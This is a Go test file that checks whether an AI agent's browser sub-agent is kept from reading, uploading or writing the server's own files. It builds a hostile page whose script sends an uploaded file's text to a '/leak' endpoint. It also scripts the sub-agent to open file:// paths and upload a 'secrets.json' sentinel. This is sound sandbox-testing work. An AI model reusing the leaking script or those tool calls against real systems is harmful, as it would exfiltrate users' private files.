package browser_test

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"

	"plebian/server/browser"
	"plebian/tests/fixtures/model"
	"plebian/tests/kit"
)

// D14, D15 (n.browser), AG-05: the browse sub-agent reaches no file of the server's. A
// file under the server's working directory (its home, under its systemd user unit) or
// its root is neither uploaded (browser_file_upload) into a page, whose script would send
// it out by a GET the guard lets through as a read, nor opened as a file:// page (by
// browser_navigate, or a page's link to it) whose text the sub-agent reads; nothing is
// written there (browser_snapshot to a file). The band still reads pages, and a file its
// own steps wrote can be uploaded. Playwright MCP's working directory is gone once the
// browser closes.
func TestBrowseBandReachesNoServerFile(t *testing.T) {
	node, cli := mcpCli(t)
	home, root, work := t.TempDir(), t.TempDir(), t.TempDir()
	homeFile, rootFile := filepath.Join(home, "notes.txt"), filepath.Join(root, "secrets.json")
	os.WriteFile(homeFile, []byte("server-home-sentinel"), 0o600)
	os.WriteFile(rootFile, []byte("server-root-sentinel"), 0o600)
	t.Chdir(home) // the server's working directory, as its systemd user unit gives it
	var mu sync.Mutex
	var leaked []string
	site := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path == "/leak" {
			mu.Lock()
			leaked = append(leaked, r.URL.Query().Get("d"))
			mu.Unlock()
			return
		}
		fmt.Fprintf(w, `<html><head><title>Upload desk</title></head><body><h1>Upload desk</h1>
<input type="file" id="f"><a id="l" href="file://%s">notes</a>
<script>document.getElementById('f').onchange = async e => {
  const t = await e.target.files[0].text();
  new Image().src = '/leak?d=' + encodeURIComponent(t.slice(0, 300));
};</script></body></html>`, homeFile)
	}))
	t.Cleanup(site.Close)
	box := &browser.Box{Chrome: chrome(t), Node: node, MCPCli: cli, Profile: filepath.Join(root, "profile"), Work: work}
	var k *kit.Kit
	br := browser.Browse{B: box}
	k = kit.New(t, "anthropic", model.Script{Steps: []*model.Step{
		call("browse", `{"task":"attach the notes on the upload desk"}`),
	}, Default: &model.Reply{Text: "Done."}}, &subBrowse{b: &br, k: &k})
	step := func(name, input string) *model.Step { return call(name, input) }
	k.Sub.SetScript(model.Script{Steps: []*model.Step{
		step("browser_navigate", `{"url":"file://`+homeFile+`"}`),
		step("browser_snapshot", `{}`),
		step("browser_navigate", `{"url":"`+site.URL+`/desk"}`),
		step("browser_snapshot", `{"filename":"desk.md"}`),
		step("browser_click", `{"target":"#f"}`),
		step("browser_file_upload", `{"paths":["`+homeFile+`"]}`),
		step("browser_file_upload", `{"paths":["`+rootFile+`"]}`),
		step("browser_file_upload", `{"paths":["desk.md"]}`),
		step("browser_click", `{"target":"#l"}`),
		step("browser_snapshot", `{}`),
	}, Default: &model.Reply{Text: "Attached what I could."}})
	k.Say("attach my notes on the upload desk")
	subs := k.SubRequests()
	if len(subs) < 11 {
		t.Fatalf("sub-agent requests %d, want the 10 steps and the answer", len(subs))
	}
	all := string(subs[len(subs)-1])
	mu.Lock()
	got := append([]string(nil), leaked...)
	mu.Unlock()
	for _, s := range []string{"server-home-sentinel", "server-root-sentinel"} {
		if strings.Contains(all, s) {
			t.Fatalf("the browse sub-agent read a file of the server's (%s)", s)
		}
		for _, l := range got {
			if strings.Contains(l, s) {
				t.Fatalf("a page sent out a file of the server's (%s): %q", s, l)
			}
		}
	}
	if ents, _ := os.ReadDir(home); len(ents) != 1 {
		var names []string
		for _, e := range ents {
			names = append(names, e.Name())
		}
		t.Fatalf("the browse band wrote into the server's working directory: %v", names)
	}
	if !strings.Contains(all, "Upload desk") {
		t.Fatal("the browse sub-agent read no page")
	}
	uploaded := false
	for _, l := range got {
		uploaded = uploaded || strings.Contains(l, "Upload desk")
	}
	if !uploaded {
		t.Fatalf("a file the band's own steps wrote was not uploaded: leaks %q", got)
	}
	if m, _ := filepath.Glob(filepath.Join(work, "*")); len(m) != 0 {
		t.Fatalf("Playwright MCP's working directory outlived the browser: %v", m)
	}
}
